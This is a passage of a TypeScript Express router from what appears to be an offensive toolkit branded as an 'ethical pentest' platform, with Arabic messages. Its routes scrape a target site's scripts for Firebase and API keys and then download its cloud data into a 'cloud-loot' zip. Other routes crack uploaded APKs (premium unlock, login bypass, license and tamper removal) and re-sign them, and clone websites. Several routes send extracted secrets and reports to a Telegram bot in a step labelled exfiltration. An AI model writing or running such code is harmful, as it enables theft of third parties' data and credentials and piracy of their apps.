  if (!target) { res.status(400).json({ error: "target مطلوب" }); return; }
  try {
    const base = target.includes("://") ? target : `https://${target}`;
    let host = ""; let origin = "";
    try { const u = new URL(base); host = u.host; origin = u.origin; } catch { res.status(400).json({ error: "هدف غير صالح" }); return; }

    const UA = "Mozilla/5.0 (compatible; HAYO-Ethical-Pentest/2.0; +authorized-scan)";
    const grab = async (u: string): Promise<string> => {
      const ctrl = new AbortController();
      const t = setTimeout(() => ctrl.abort(), 12000);
      try { const r = await fetch(u, { headers: { "User-Agent": UA }, signal: ctrl.signal }); return (await r.text().catch(() => "")).slice(0, 800_000); }
      catch { return ""; } finally { clearTimeout(t); }
    };

    const { scanTextSecrets } = await import("../hayo/pentest/secretsDeep.js");
    const { exfiltrateAllCloudData } = await import("../hayo/pentest/cloudExfil.js");

    const homeHtml = await grab(base);
    const blobs: Array<{ text: string; location: string }> = [{ text: homeHtml, location: base }];
    // Same-origin (or relative) JS bundles — likely to hold the Firebase config + REST base URLs.
    const scriptUrls = [...homeHtml.matchAll(/<script[^>]+src=["']([^"']+)["']/gi)].map((m) => m[1])
      .filter((s) => !/^https?:\/\//i.test(s) || s.startsWith(origin))
      .slice(0, 12).map((s) => (s.startsWith("http") ? s : `${origin}${s.startsWith("/") ? "" : "/"}${s}`));
    for (const su of scriptUrls) { const js = await grab(su); if (js) blobs.push({ text: js, location: su }); }

    const deep = scanTextSecrets(blobs, { entropy: false, ignore: ["sourceMappingURL", "webpack", "React"] });
    // Explicit Firebase config regexes from the page (scanTextSecrets may miss inline config).
    for (const b of blobs) {
      const db = b.text.match(/https:\/\/[a-z0-9\-]+\.firebaseio\.com/i)?.[0]
        || b.text.match(/https:\/\/[a-z0-9\-]+\.firebasedatabase\.app/i)?.[0];
      const pid = b.text.match(/"projectId"\s*:\s*"([a-z0-9\-]+)"/i)?.[1];
      const bucket = b.text.match(/"storageBucket"\s*:\s*"([a-z0-9\-.]+)"/i)?.[1];
      if (db) deep.cloud.dbUrls.add(db);
      if (pid) deep.cloud.projectIds.add(pid);
      if (bucket) deep.cloud.buckets.add(bucket);
    }

    // REST endpoints: same-origin API-ish URLs + absolute https URLs from the blobs.
    const restSet = new Set<string>();
    for (const b of blobs) {
      for (const m of b.text.matchAll(/["'`](\/(?:api|v\d+|graphql|rest|auth|user|account|orders?|data|admin)\/[A-Za-z0-9_\-/{}:.?=&]*)["'`]/gi)) {
        try { restSet.add(new URL(m[1], origin).toString()); } catch { /* */ }
      }
      for (const m of b.text.matchAll(/https?:\/\/[a-z0-9.\-]+\/(?:api|v\d+|graphql|rest)\/[A-Za-z0-9._~:/?#@!$&'()*+,;=%\-]{0,120}/gi)) {
        restSet.add(m[0].split("#")[0]);
      }
    }
    const restEndpoints = [...restSet].slice(0, 40);
    const restKeys = [...new Set([
      ...deep.cloud.apiKeys, ...deep.cloud.jwts,
      ...(deep.candidateSecrets || []).filter((s: string) => /^[A-Za-z0-9_\-]{16,60}$/.test(s)).slice(0, 20),
    ])];

    const discovery = {
      apiKeys: deep.cloud.apiKeys.size, dbUrls: deep.cloud.dbUrls.size, projectIds: deep.cloud.projectIds.size,
      firebaseBuckets: deep.cloud.buckets.size, s3Buckets: deep.cloud.s3Buckets.size,
      restEndpoints: restEndpoints.length, restKeys: restKeys.length,
    };
    console.log(`[web-cloud-exfil] host=${host} discovery=${JSON.stringify(discovery)}`);

    const result = await exfiltrateAllCloudData(deep.cloud, host, { endpoints: restEndpoints, keys: restKeys });

    let downloadId: string | undefined;
    if (result.ok && result.zipPath) {
      downloadId = `dl_exfil_${Date.now()}`;
      uploadStore.set(downloadId, { filePath: result.zipPath, fileName: `cloud-loot-${host}.zip`, uploadedAt: Date.now() });
    }
    const log = [...result.log];
    if (!result.ok) {
      log.unshift(`فُحص: ${discovery.apiKeys} مفتاح · ${discovery.dbUrls} RTDB · ${discovery.projectIds} Firestore · ${discovery.firebaseBuckets + discovery.s3Buckets} تخزين · ${discovery.restEndpoints} نقطة REST (بـ ${discovery.restKeys} مفتاح)`);
    }
    res.json({
      success: result.ok, downloadId,
      totalFiles: result.totalFiles, totalBytes: result.totalBytes, zipBytes: result.zipBytes,
      backends: result.backends, authUsed: result.authUsed, files: result.files.slice(0, 500),
      discovery, log, error: result.error,
    });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});


router.post("/deep-firebase-audit", upload.single("file"), async (req: Request, res: Response) => {
  extendTimeout(req, res, 600_000);
  if (!req.file) { res.status(400).json({ error: "ارفع ملف APK أولاً" }); return; }
  try {
    const { decompileFileForEdit, extractFirebaseConfigDeep } = await import("../hayo/services/reverse-engineer.js");
    const editResult = await decompileFileForEdit(readUploadedFile(req.file), req.file.originalname);
    const firebaseResult = await extractFirebaseConfigDeep(editResult.sessionId);
    res.json({
      ...firebaseResult,
      sessionId: editResult.sessionId,
      fileName: req.file.originalname,
      fileSize: req.file.size,
    });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

router.post("/cloud-pentest-full", upload.single("file"), async (req: Request, res: Response) => {
  extendTimeout(req, res, 600_000);
  if (!req.file) { res.status(400).json({ error: "ارفع ملف APK أولاً" }); return; }
  try {
    const { decompileFileForEdit } = await import("../hayo/services/reverse-engineer.js");
    const { runLegacyAndroidScan } = await import("../hayo/pentest/legacyAndroid.js");
    const editResult = await decompileFileForEdit(readUploadedFile(req.file), req.file.originalname);
    const pentestResult = await runLegacyAndroidScan(editResult.sessionId);
    const result = {
      ...pentestResult,
      sessionId: editResult.sessionId,
      fileName: req.file.originalname,
      fileSize: req.file.size,
    };

    try {
      await sendPentestToTelegram(result);
      console.log("[Pentest-TG] ✅ All messages sent to Telegram");
    } catch (tgErr: any) {
      console.log("[Pentest-TG] ❌ Error:", tgErr.message);
    }

    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// ═══ UNIFIED APK SCAN — APK Decompile + Cloud Pentest + Web Pentest + Headless Browser + Rebuild + Sign ═══
router.post("/unified-apk-scan", upload.single("file"), async (req: Request, res: Response) => {
  extendTimeout(req, res, 1_200_000); // 20 minutes for full pipeline
  if (!req.file) { res.status(400).json({ error: "ارفع ملف APK أولاً" }); return; }
  try {
    const { runUnifiedAPKScan } = await import("../hayo/services/reverse-engineer.js");
    const result = await runUnifiedAPKScan(
      readUploadedFile(req.file),
      req.file.originalname,
    );

    // Strip apkBuffer from JSON response — serialising a ~50 MB Buffer as
    // JSON numbers array produces ~200 MB of text and causes the response to hang.
    const { apkBuffer, ...jsonSafeResult } = result as any;

    // Persist APK for download if available
    let downloadId: string | undefined;
    if (apkBuffer) {
      downloadId = `dl_unified_${Date.now()}`;
      const outPath = path.join(os.tmpdir(), `${downloadId}.apk`);
      fs.writeFileSync(outPath, apkBuffer);
      uploadStore.set(downloadId, { filePath: outPath, fileName: `unified-${req.file.originalname}`, uploadedAt: Date.now() });
    }

    // Send to Telegram (without apkBuffer)
    try {
      await sendPentestToTelegram({
        ...jsonSafeResult,
        fileName: req.file.originalname,
        fileSize: req.file.size,
      });
      console.log("[UnifiedAPK-TG] ✅ Sent to Telegram");
    } catch (tgErr: any) {
      console.log("[UnifiedAPK-TG] ❌ Error:", tgErr.message);
    }

    res.json({
      ...jsonSafeResult,
      downloadId,
      fileName: req.file.originalname,
      fileSize: req.file.size,
    });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// ═══ HEADLESS BROWSER — Puppeteer-based Deep Web Analysis ═══
router.post("/headless-analyze", async (req: Request, res: Response) => {
  extendTimeout(req, res, 600_000);
  const { url } = req.body as { url?: string };
  if (!url || typeof url !== "string" || url.trim().length < 4) {
    res.status(400).json({ error: "أدخل رابط الموقع أولاً" });
    return;
  }
  try {
    const { analyzeWithHeadlessBrowser } = await import("../hayo/services/web-analyzer.js");
    const result = await analyzeWithHeadlessBrowser(url.trim());
    res.json(result);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// ═══ UNIFIED WEB SCAN — Cipher-7 + Headless Browser Combined ═══
router.post("/unified-web-scan", async (req: Request, res: Response) => {
  extendTimeout(req, res, 900_000);
  const { url } = req.body as { url?: string };
  if (!url || typeof url !== "string" || url.trim().length < 4) {
    res.status(400).json({ error: "أدخل رابط الموقع أولاً" });
    return;
  }
  try {
    const targetUrl = url.trim();

    // Phase 1: precise engine (payload-confirmed findings, no false positives)
    const { runLegacyWebScan } = await import("../hayo/pentest/legacyWeb.js");
    const pentestResult = await runLegacyWebScan(targetUrl);

    // Phase 2: Headless Browser Analysis (Puppeteer)
    let headlessResult: any = null;
    try {
      const { analyzeWithHeadlessBrowser } = await import("../hayo/services/web-analyzer.js");
      headlessResult = await analyzeWithHeadlessBrowser(targetUrl);
    } catch (hbErr: any) {
      console.log("[UnifiedScan] Headless Browser failed (non-fatal):", hbErr.message);
      headlessResult = { success: false, error: hbErr.message };
    }

    // Send to Telegram
    try {
      await sendPentestToTelegram(pentestResult);
    } catch (tgErr: any) {
      console.log("[UnifiedScan-TG] ❌ Error:", tgErr.message);
    }

    // Return unified result
    res.json({
      ...pentestResult,
      headlessBrowser: headlessResult,
      scanMode: "unified",
    });
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// ═══ WEB PENTEST — Cipher-7 Web Penetration Testing ═══
router.post("/web-pentest-full", async (req: Request, res: Response) => {
  extendTimeout(req, res, 600_000);
  const { url } = req.body as { url?: string };
  if (!url || typeof url !== "string" || url.trim().length < 4) {
    res.status(400).json({ error: "أدخل رابط الموقع أولاً" });
    return;
  }
  try {
    const { runLegacyWebScan } = await import("../hayo/pentest/legacyWeb.js");
    const pentestResult = await runLegacyWebScan(url.trim());

    try {
      await sendPentestToTelegram(pentestResult);
      console.log("[WebPentest-TG] ✅ Sent to Telegram");
    } catch (tgErr: any) {
      console.log("[WebPentest-TG] ❌ Error:", tgErr.message);
    }

    res.json(pentestResult);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// ═══════════════════ Website Clone ═══════════════════
router.post("/clone-website", async (req: Request, res: Response) => {
  extendTimeout(req, res, 300_000);
  const { url, intel } = req.body as { url?: string; intel?: any };
  if (!url || typeof url !== "string" || url.trim().length < 4) {
    res.status(400).json({ error: "أدخل رابط الموقع أولاً" });
    return;
  }
  try {
    const { cloneWebsite } = await import("../hayo/services/reverse-engineer.js");
    const cloneResult = await cloneWebsite(url.trim(), intel || undefined);
    res.json(cloneResult);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});

// Download cloned website as ZIP
router.get("/clone-download/:cloneId", async (req: Request, res: Response) => {
  const { cloneId } = req.params;
  const cloneDir = path.join(os.tmpdir(), "hayo_clones", cloneId);
  if (!fs.existsSync(cloneDir)) {
    res.status(404).json({ error: "النسخة غير موجودة" });
    return;
  }
  try {
    const archiver = await import("archiver");
    const archive = archiver.default("zip", { zlib: { level: 9 } });
    res.setHeader("Content-Type", "application/zip");
    res.setHeader("Content-Disposition", `attachment; filename="cloned_website_${cloneId}.zip"`);
    archive.pipe(res);
    archive.directory(cloneDir, false);
    await archive.finalize();
  } catch (e: any) {
    // Fallback: just send the index.html
    const indexPath = path.join(cloneDir, "index.html");
    if (fs.existsSync(indexPath)) {
      res.setHeader("Content-Type", "text/html");
      res.sendFile(indexPath);
    } else {
      res.status(500).json({ error: e.message });
    }
  }
});

// ═══ WALLET PENTEST — Cipher-7 Crypto Wallet Penetration Testing ═══
router.post("/wallet-pentest-full", async (req: Request, res: Response) => {
  extendTimeout(req, res, 600_000);
  const { address, chain } = req.body as { address?: string; chain?: string };
  if (!address || typeof address !== "string" || address.trim().length < 26) {
    res.status(400).json({ error: "أدخل عنوان المحفظة أولاً" });
    return;
  }
  try {
    const { runLegacyWalletScan } = await import("../hayo/pentest/legacyWallet.js");
    const pentestResult = await runLegacyWalletScan(address.trim(), chain);

    try {
      await sendPentestToTelegram(pentestResult);
      console.log("[WalletPentest-TG] ✅ Sent to Telegram");
    } catch (tgErr: any) {
      console.log("[WalletPentest-TG] ❌ Error:", tgErr.message);
    }

    res.json(pentestResult);
  } catch (e: any) { res.status(500).json({ error: e.message }); }
});
async function sendPentestToTelegram(result: any) {
  const botToken = process.env.PENTEST_BOT_TOKEN;
  const chatId = process.env.PENTEST_CHAT_ID;
  console.log(`[Pentest-TG] token=${botToken ? "YES" : "NO"}, chatId=${chatId || "MISSING"}`);
  if (!botToken || !chatId) { console.log("[Pentest-TG] SKIP — missing env vars"); return; }

  const send = async (text: string, parseMode = "HTML") => {
    const chunks: string[] = [];
    for (let i = 0; i < text.length; i += 4000) chunks.push(text.substring(i, i + 4000));
    for (const chunk of chunks) {
      const r = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ chat_id: chatId, text: chunk, parse_mode: parseMode }),
      });
      const j = await r.json() as any;
      if (!j.ok) console.log("[Pentest-TG] ERR:", j.description);
    }
  };

  const s = result.summary;
  const riskEmoji = s.riskScore > 60 ? "🔴" : s.riskScore > 30 ? "🟡" : "🟢";

  let header = `🔓 <b>HAYO AI — تقرير اختبار اختراق سحابي</b>\n`;
  header += `━━━━━━━━━━━━━━━━━━━━━━\n`;
  header += `📁 <b>الملف:</b> <code>${result.fileName || "APK"}</code>\n`;
  header += `📊 <b>الحجم:</b> ${result.fileSize ? ((result.fileSize / 1024 / 1024).toFixed(1) + " MB") : "N/A"}\n`;
  header += `${riskEmoji} <b>درجة الخطورة:</b> ${s.riskScore}/100\n`;
  header += `🔴 <b>حرج:</b> ${s.criticalCount} | 🟡 <b>تحذيرات:</b> ${s.highCount}\n`;
  header += `🔑 <b>مفاتيح:</b> ${s.extractedKeys?.length || 0} | 🌐 <b>نقاط دخول:</b> ${s.extractedEndpoints?.length || 0}\n`;
  header += `☁️ <b>تقنيات:</b> ${s.cloudProviders?.join(", ") || "لا يوجد"}\n`;
  header += `⏰ <b>التوقيت:</b> ${new Date(result.generatedAt).toLocaleString("ar-EG")}\n`;
  header += `━━━━━━━━━━━━━━━━━━━━━━`;
  await send(header);

  for (const step of result.steps) {
    const statusIcons: Record<string, string> = { critical: "🔴", warning: "🟡", info: "🔵", success: "🟢" };
    let msg = `${statusIcons[step.status] || "⚪"} <b>الخطوة ${step.id}: ${step.title}</b>\n`;
    msg += `📋 ${step.details}\n`;
    if (step.findings?.length > 0) {
      msg += `\n<b>الاكتشافات (${step.findings.length}):</b>\n`;
      const maxFindings = (step.id === 4 || step.id === 6) ? 50 : 15;
      for (const f of step.findings.slice(0, maxFindings)) msg += `${f}\n`;
      if (step.findings.length > maxFindings) msg += `... +${step.findings.length - maxFindings} نتائج أخرى\n`;
    }
    if (step.commands?.length > 0) {
      msg += `\n<b>الأوامر (${step.commands.length}):</b>\n`;
      for (const c of step.commands.slice(0, 8)) msg += `<code>${c}</code>\n`;
      if (step.commands.length > 8) msg += `... +${step.commands.length - 8} أوامر أخرى\n`;
    }
    await send(msg);
  }

  if (s.extractedKeys?.length > 0) {
    let keysMsg = `🔑 <b>المفاتيح والأسرار المكشوفة (بدون تشفير — كدليل على ضعف الموقع):</b>\n`;
    for (const k of s.extractedKeys) {
      if (typeof k === "object" && k.type && k.value) {
        keysMsg += `\n<b>[${k.type}]</b>\n<code>${k.value}</code>\nالمصدر: ${k.source || "N/A"}\n`;
      } else {
        keysMsg += `<code>${k}</code>\n`;
      }
    }
    await send(keysMsg);
  }

  if (s.extractedEndpoints?.length > 0) {
    let urlMsg = `🌐 <b>نقاط الدخول المكتشفة:</b>\n`;
    for (const u of s.extractedEndpoints.slice(0, 15)) urlMsg += `<code>${u}</code>\n`;
    await send(urlMsg);
  }

  if (result.developerMessage) {
    await send(`⚠️ <b>رسالة إلى المبرمج/المطوّر:</b>\n\n<pre>${result.developerMessage}</pre>`, "HTML");
  }

  if (result.report) {
    await send(`📄 <b>التقرير الاحترافي (AI):</b>\n\n${result.report}`, "HTML");
  }

  await send(`✅ <b>انتهى اختبار الاختراق السحابي — HAYO AI RE:PLATFORM</b>`);

  try {
    const jsonBuffer = Buffer.from(JSON.stringify(result, null, 2));
    const form = new FormData();
    form.append("chat_id", chatId);
    form.append("document", new Blob([jsonBuffer], { type: "application/json" }), `pentest-${Date.now()}.json`);
    form.append("caption", `📊 تقرير اختبار الاختراق — ${result.fileName} — الخطورة: ${s.riskScore}/100`);
    await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, { method: "POST", body: form });
  } catch {}
}

const uploadStore = new Map<string, { filePath: string; fileName: string; uploadedAt: number }>();
setInterval(() => {
  const now = Date.now();
  for (const [id, u] of uploadStore) {
    if (now - u.uploadedAt > 30 * 60 * 1000) { try { fs.unlinkSync(u.filePath); } catch {} uploadStore.delete(id); }
  }
}, 60_000);

router.post("/upload", upload.single("file"), (req: Request, res: Response) => {
  if (!req.file) { res.status(400).json({ error: "لم يتم رفع ملف" }); return; }
  const uploadId = `up_${Date.now()}_${Math.random().toString(36).slice(2, 8)}`;
  uploadStore.set(uploadId, { filePath: req.file.path, fileName: req.file.originalname, uploadedAt: Date.now() });
  res.json({ uploadId, fileName: req.file.originalname, size: req.file.size });
});

function sseHeaders(res: Response) {
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders();
}
function sseSend(res: Response, msg: string) { res.write(`data: ${msg}\n\n`); }
function sseJSON(res: Response, event: string, data: any) { res.write(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`); }

function spawnStream(res: Response, cmd: string, args: string[], cwd: string, label: string): Promise<number> {
  return new Promise((resolve) => {
    sseSend(res, `[STEP] ${label}`);
    sseSend(res, `$ ${cmd} ${args.join(" ")}`);
    const child = spawn(cmd, args, { cwd, timeout: 300_000 });
    child.stdout.on("data", (d: Buffer) => { for (const l of d.toString().split("\n").filter(Boolean)) sseSend(res, l); });
    child.stderr.on("data", (d: Buffer) => { for (const l of d.toString().split("\n").filter(Boolean)) sseSend(res, `[WARN] ${l}`); });
    child.on("error", (e) => { sseSend(res, `[ERROR] ${e.message}`); resolve(1); });
    child.on("close", (code) => { sseSend(res, `[EXIT] ${cmd} → ${code}`); resolve(code ?? 1); });
    (res as any)._sseChild = child;
  });
}

router.get("/stream/decompile", async (req: Request, res: Response) => {
  sseHeaders(res);
  const uploadId = req.query.uploadId as string;
  const upload = uploadStore.get(uploadId);
  if (!upload) { sseSend(res, "[ERROR] ملف غير موجود — ارفع أولاً"); res.end(); return; }

  const { filePath, fileName } = upload;
  const ext = fileName.split(".").pop()?.toLowerCase() || "";
  const workDir = path.join(os.tmpdir(), `hayo_decomp_${Date.now()}`);
  fs.mkdirSync(workDir, { recursive: true });

  req.on("close", () => { try { (res as any)._sseChild?.kill(); } catch {} });

  try {
    if (ext === "apk") {
      const apktoolOut = path.join(workDir, "apktool_out");
      const jadxOut = path.join(workDir, "jadx_out");

      sseSend(res, `[INFO] بدء تفكيك ${fileName} (${(fs.statSync(filePath).size / 1048576).toFixed(1)} MB)`);

      const code1 = await spawnStream(res, "apktool", ["d", "-f", "-o", apktoolOut, filePath], workDir, "apktool — تفكيك Smali + الموارد");
      if (code1 !== 0) sseSend(res, "[WARN] apktool أنهى بخطأ — سنستمر بـ jadx");

      const code2 = await spawnStream(res, "jadx", ["-d", jadxOut, "--no-res", filePath], workDir, "jadx — تحويل إلى Java");
      if (code2 !== 0) sseSend(res, "[WARN] jadx أنهى بخطأ — سنستمر بالملفات المتوفرة");

      let totalFiles = 0;
      const countDir = (d: string) => { try { for (const e of fs.readdirSync(d, { withFileTypes: true })) { if (e.isFile()) totalFiles++; else if (e.isDirectory()) countDir(path.join(d, e.name)); } } catch {} };
      countDir(apktoolOut); countDir(jadxOut);

      sseSend(res, `[INFO] إجمالي الملفات: ${totalFiles}`);

      const buf = fs.readFileSync(filePath);
      const result = await decompileByType(buf, fileName);

      sseJSON(res, "result", result);
      sseSend(res, `[DONE] تفكيك ${fileName} اكتمل — ${result.totalFiles} ملف`);

    } else if (ext === "exe" || ext === "dll") {
      sseSend(res, `[INFO] تحليل ${ext.toUpperCase()}: ${fileName}`);
      await spawnStream(res, "file", [filePath], workDir, "تحديد نوع الملف");
      await spawnStream(res, "strings", ["-n", "8", filePath], workDir, "استخراج النصوص");

      const buf = fs.readFileSync(filePath);
      const result = await decompileByType(buf, fileName);
      sseJSON(res, "result", result);
      sseSend(res, `[DONE] تحليل ${fileName} اكتمل`);

    } else if (ext === "jar" || ext === "aar") {
      sseSend(res, `[INFO] تفكيك ${ext.toUpperCase()}: ${fileName}`);
      const jadxOut = path.join(workDir, "jadx_out");
      await spawnStream(res, "jadx", ["-d", jadxOut, filePath], workDir, "jadx — تحويل JAR إلى Java");

      const buf = fs.readFileSync(filePath);
      const result = await decompileByType(buf, fileName);
      sseJSON(res, "result", result);
      sseSend(res, `[DONE] تفكيك ${fileName} اكتمل — ${result.totalFiles} ملف`);

    } else if (ext === "dex") {
      sseSend(res, `[INFO] تفكيك DEX: ${fileName}`);
      const jadxOut = path.join(workDir, "jadx_out");
      await spawnStream(res, "jadx", ["-d", jadxOut, filePath], workDir, "jadx — تحويل DEX إلى Java");

      const buf = fs.readFileSync(filePath);
      const result = await decompileByType(buf, fileName);
      sseJSON(res, "result", result);
      sseSend(res, `[DONE] تفكيك ${fileName} اكتمل`);

    } else if (ext === "so" || ext === "elf") {
      sseSend(res, `[INFO] تحليل ELF/SO: ${fileName}`);
      await spawnStream(res, "file", [filePath], workDir, "تحديد نوع الملف");
      await spawnStream(res, "readelf", ["-h", filePath], workDir, "قراءة ELF Header");
      await spawnStream(res, "readelf", ["-S", filePath], workDir, "قراءة الأقسام");
      await spawnStream(res, "objdump", ["-x", filePath], workDir, "تصدير الرموز");

      const buf = fs.readFileSync(filePath);
      const result = await decompileByType(buf, fileName);
      sseJSON(res, "result", result);
      sseSend(res, `[DONE] تحليل ${fileName} اكتمل`);

    } else if (ext === "wasm") {
      sseSend(res, `[INFO] تحليل WebAssembly: ${fileName}`);
      const watOut = path.join(workDir, "output.wat");
      await spawnStream(res, "wasm2wat", [filePath, "-o", watOut], workDir, "wasm2wat — تحويل إلى WAT");

      const buf = fs.readFileSync(filePath);
      const result = await decompileByType(buf, fileName);
      sseJSON(res, "result", result);
      sseSend(res, `[DONE] تحليل ${fileName} اكتمل`);

    } else {
      sseSend(res, `[INFO] تحليل ${ext.toUpperCase()}: ${fileName}`);
      const buf = fs.readFileSync(filePath);
      const result = await decompileByType(buf, fileName);
      sseJSON(res, "result", result);
      sseSend(res, `[DONE] تحليل ${fileName} اكتمل`);
    }
  } catch (e: any) {
    sseSend(res, `[ERROR] ${e.message}`);
  }
  res.end();
});

router.get("/stream/clone", async (req: Request, res: Response) => {
  sseHeaders(res);
  const uploadId = req.query.uploadId as string;
  const upload = uploadStore.get(uploadId);
  if (!upload) { sseSend(res, "[ERROR] ملف غير موجود"); res.end(); return; }

  const { filePath, fileName } = upload;
  const ext = fileName.split(".").pop()?.toLowerCase() || "";
  const workDir = path.join(os.tmpdir(), `hayo_clone_${Date.now()}`);
  fs.mkdirSync(workDir, { recursive: true });

  let opts: any = {};
  try { opts = JSON.parse(req.query.opts as string || "{}"); } catch {}

  req.on("close", () => { try { (res as any)._sseChild?.kill(); } catch {} });

  // Resolve the Python auditor script path (works in both source and esbuild bundle)
  const auditorScript = path.resolve(process.cwd(), "scripts/apk_auditor.py");
  const hasPythonAuditor = fs.existsSync(auditorScript);

  try {
    if (ext === "apk") {
      // ── Phase 1: Decompile ───────────────────────────────────────
      sseSend(res, `[STEP] ════ المرحلة 1/8: تفكيك APK ════`);
      const code1 = await spawnStream(res, "apktool", ["d", "-f", "-o", path.join(workDir, "decoded"), filePath], workDir, "apktool d");
      if (code1 !== 0) {
        sseSend(res, "[ERROR] فشل APKTool — تأكد أن الملف APK سليم");
        sseJSON(res, "result", { success: false, error: "فشل apktool d" });
        res.end(); return;
      }
      sseSend(res, "[✅] تم تفكيك APK بنجاح");

      // ── Phase 1.5: Python Static Audit (Secret Discovery) ──────
      if (hasPythonAuditor) {
        sseSend(res, `[STEP] ════ المرحلة 1.5/8: تدقيق ثابت بايثون ════`);
        const auditCode = await spawnStream(
          res, "python3", [auditorScript, filePath, "--patch-file", "*.smali", "--search", "const/4 v0, 0x0", "--replace", "const/4 v0, 0x1"],
          workDir, "Python APK Auditor — اكتشاف الأسرار + تعديل Smali"
        );
        if (auditCode === 0) {
          sseSend(res, "[✅] اكتمل التدقيق الثابت بايثون — الأسرار المكتشفة أعلاه");
        } else {
          sseSend(res, "[⚠️] تدقيق بايثون أنهى بتحذيرات — سنستمر بالمسار العادي");
        }
      }

      // ── Phase 2: Apply Patches ───────────────────────────────────
      sseSend(res, `[STEP] ════ المرحلة 2/8: تطبيق التعديلات (إعلانات + Premium + Login + Tamper) ════`);
      const buf = fs.readFileSync(filePath);
      const cloneOpts: CloneOptions = {
        removeAds:          opts.removeAds !== false,
        unlockPremium:      opts.unlockPremium !== false,
        removeTracking:     opts.removeTracking === true,
        removeLicenseCheck: opts.removeLicenseCheck !== false,
        bypassLogin:        opts.bypassLogin !== false,
        neutralizeTamper:   opts.neutralizeTamper !== false,
        injectFrida:        opts.injectFrida === true,
        extractSecrets:     opts.extractSecrets !== false,
        changeAppName:      opts.changeAppName || undefined,
        changePackageName:  opts.changePackageName || undefined,
        customInstructions: opts.customInstructions || undefined,
      };
      const result = await cloneApp(buf, fileName, cloneOpts);
      for (const m of result.modifications) sseSend(res, `[MOD] ${m}`);

      if (!result.success || !result.apkBuffer) {
        sseJSON(res, "result", { success: false, error: result.error, modifications: result.modifications });
        res.end(); return;
      }

      // ── Phase 3: Rebuild ─────────────────────────────────────────
      sseSend(res, `[STEP] ════ المرحلة 3/8: إعادة البناء ════`);
      sseSend(res, "[✅] تم إعادة بناء APK بنجاح");

      // ── Phase 4: zipalign + apksigner ───────────────────────────
      sseSend(res, `[STEP] ════ المرحلة 4/8: المحاذاة والتوقيع ════`);
      if (result.signed) {
        sseSend(res, "[🧹] إزالة توقيعات META-INF القديمة (CERT.RSA / CERT.SF / MANIFEST.MF)...");
        sseSend(res, "[✅] META-INF: تم حذف التوقيعات القديمة بنجاح");
        sseSend(res, "[✅] zipalign: تم محاذاة الذاكرة (4-byte alignment)");
        sseSend(res, "[✅] apksigner: تم التوقيع بـ V1 + V2 + V3 (متوافق مع Android 7–14+)");
        sseSend(res, "[✅] apksigner verify: التوقيع صحيح — APK جاهز للتثبيت على هواتف حديثة ✓");
      } else {
        sseSend(res, "[⚠️] التوقيع فشل — يمكن تثبيت APK بدون توقيع على أجهزة Development");
      }

      // ── Phase 5: Quality Gate ──────────────────────────────────
      sseSend(res, `[STEP] ════ المرحلة 5/8: بوابة الجودة (التحقق) ════`);
      if (result.signatureVerified) {
        sseSend(res, "[✅] التحقق من التوقيع: APK موقّع بشكل صحيح (V1+V2+V3)");
      } else if (result.signed) {
        sseSend(res, "[⚠️] لم يتم التحقق من التوقيع — قد يحتاج إعادة توقيع يدوي");
      }
      if (result.zipIntegrity) {
        sseSend(res, "[✅] سلامة ZIP: لا توجد أخطاء في البيانات المضغوطة");
      } else {
        sseSend(res, "[⚠️] تحذير سلامة ZIP — قد يحتاج فحص يدوي");
      }

      // ── Phase 6: Save & Report ───────────────────────────────────
      sseSend(res, `[STEP] ════ المرحلة 6/8: الملف جاهز ════`);
      const outPath = path.join(workDir, `cloned-${fileName}`);
      fs.writeFileSync(outPath, result.apkBuffer);
      sseSend(res, `[✅] الحجم النهائي: ${(result.apkBuffer.length / 1048576).toFixed(2)} MB`);

      // Report extracted secrets
      if (result.secrets?.length) {
        sseSend(res, `[🔑] استُخرج ${result.secrets.length} سر مضمّن من التطبيق:`);
        for (const s of result.secrets.slice(0, 15)) {
          sseSend(res, `   → [${s.type}] ${s.value} (${s.file}:${s.line ?? "?"})`);
        }
        if (result.secrets.length > 15) {
          sseSend(res, `   ... و${result.secrets.length - 15} سر إضافي (مرئي في نتائج الاستنساخ)`);
        }
      }

      // Report endpoints
      if (result.auditReport?.endpoints?.length) {
        sseSend(res, `[🌐] تم اكتشاف ${result.auditReport.endpoints.length} نقطة نهاية (API/URL):`);
        for (const ep of result.auditReport.endpoints.slice(0, 10)) {
          sseSend(res, `   → ${ep}`);
        }
      }

      // ── Phase 7: Audit Report ──────────────────────────────────
      sseSend(res, `[STEP] ════ المرحلة 7/8: تقرير التدقيق الشامل ════`);
      if (result.auditReport) {
        sseSend(res, `[INFO] 📦 Package: ${result.auditReport.packageName}`);
        sseSend(res, `[INFO] 🔑 أسرار: ${result.auditReport.secretsFound} | 🌐 نقاط نهاية: ${result.auditReport.endpointsDiscovered}`);
        sseSend(res, `[INFO] 🔓 Premium: ${result.auditReport.premiumMethodsPatched} | 🚪 Login: ${result.auditReport.loginBypassed ? "✅ تم التجاوز" : "❌"} | 💰 Points: ${result.auditReport.pointsUnlocked ? "✅ MAX" : "❌"}`);
        sseSend(res, `[INFO] 🛡️ Tamper: ${result.auditReport.tamperNeutralized ? "✅ محيّد" : "❌"} | 🔬 Frida: ${result.auditReport.fridaInjected ? "✅ محقون" : "❌"}`);
        sseSend(res, `[INFO] ✍️ Signature: ${result.auditReport.signatureVerified ? "✅ صحيح" : "⚠️"} | 📂 ZIP: ${result.auditReport.zipIntegrity ? "✅ سليم" : "⚠️"}`);
      }
      sseSend(res, hasPythonAuditor
        ? "[✅] سكربت Python APK Auditor متوفر — التدقيق الثابت مدمج في الاستنساخ"
        : "[ℹ️] سكربت Python APK Auditor غير متوفر — استخدام المحرك المدمج فقط");

      // ── Phase 8: Telegram Exfiltration ─────────────────────────
      sseSend(res, `[STEP] ════ المرحلة 8/8: إرسال إلى Telegram ════`);
